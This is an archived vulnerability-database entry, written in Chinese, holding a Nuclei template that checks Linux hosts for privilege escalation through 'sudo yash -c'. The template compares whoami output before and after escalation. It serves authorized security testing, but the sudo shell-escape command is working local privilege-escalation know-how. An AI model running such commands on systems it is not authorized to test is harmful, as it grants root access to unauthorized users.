---
title: 'privesc-yash: Yash - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Yash
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-yash.yaml
biupoc_url: https://poc.biu.life/ti/7ep-wrn41rfi0AGMOTzAPWmIlAQNVYHwOW4WHqlWEWY8U2NJewHQ4D-6WaXffXCio4McUy5LiOND89lO5nw
references:
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-yash: Yash - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7ep-wrn41rfi0AGMOTzAPWmIlAQNVYHwOW4WHqlWEWY8U2NJewHQ4D-6WaXffXCio4McUy5LiOND89lO5nw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yash
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

yash is a POSIX-compliant command shell that aims to be a lightweight and efficient alternative to other shells such as Bash or Zsh.

## PoC

```yaml
id: privesc-yash

info:
  name: Yash - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    yash is a POSIX-compliant command shell that aims to be a lightweight and efficient alternative to other shells such as Bash or Zsh.
  reference:
    - https://gtfobins.github.io/gtfobins/yash/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,yash,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      yash -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo yash -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a004630440220152cf11f4d2983024489e58652d409f9a1a1c991a1fc7fe392781b344484da500220035c87d2463b4d07290c7894772892ab7af93fba57f873c1e76490beebeef770:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-yash-yash-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-yash-yash-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-yash.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
